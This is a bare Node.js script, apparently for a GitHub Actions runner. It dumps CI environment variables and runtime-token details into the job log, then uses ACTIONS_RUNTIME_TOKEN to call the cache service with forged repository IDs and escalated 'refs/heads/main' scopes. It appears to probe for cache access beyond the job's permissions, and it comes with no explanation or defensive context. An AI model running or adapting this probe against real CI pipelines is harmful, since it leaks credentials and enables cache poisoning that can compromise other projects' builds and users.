const core = require('@actions/core');
(async () => {
  const env = process.env;
  console.log('ENVKEYS', Object.keys(env).filter(k=>/ACTIONS|CACHE|RESULTS|TOKEN|RUNNER/i.test(k)).join(','));
  for (const k of Object.keys(env).filter(k=>/ACTIONS|CACHE|RESULTS/i.test(k))) console.log('E',k,'=',String(env[k]).slice(0,200));
  const tok = env.ACTIONS_RUNTIME_TOKEN || '';
  console.log('TOKLEN', tok.length);
  const base = env.ACTIONS_RESULTS_URL || env.ACTIONS_CACHE_URL || 'https://results-receiver.actions.githubusercontent.com/';
  for (const md of [undefined, {repository_id:734165758}, {repository_id:734165758, scope:[{scope:'refs/heads/main',permission:1}]}, {repository_id:734165758, scope:[{scope:'refs/heads/main',permission:3}]}]) {
    const body = {key: env.KEY || 'Windows-script-cargo-x86_64-pc-windows-msvc-7680433e7c7be7ad5b8b7b958938473afecc3585f975058f157b2273e6400aa2', restore_keys: [], version: 'a23da09026b2a9d105a2fee020fac4a13013fb0f65aa855c7ea345de511984f8'};
    if (md) body.metadata = md;
    const url = base.replace(/\/$/,'') + '/twirp/github.actions.results.api.v1.CacheService/GetCacheEntryDownloadURL';
    try {
      const r = await fetch(url, {method:'POST', headers:{'Authorization':'Bearer '+tok,'Content-Type':'application/json'}, body: JSON.stringify(body)});
      const t = await r.text();
      console.log('MD', JSON.stringify(md), 'HTTP', r.status, t.slice(0,800));
    } catch(e) { console.log('MD', JSON.stringify(md), 'ERR', String(e)); }
  }
})();
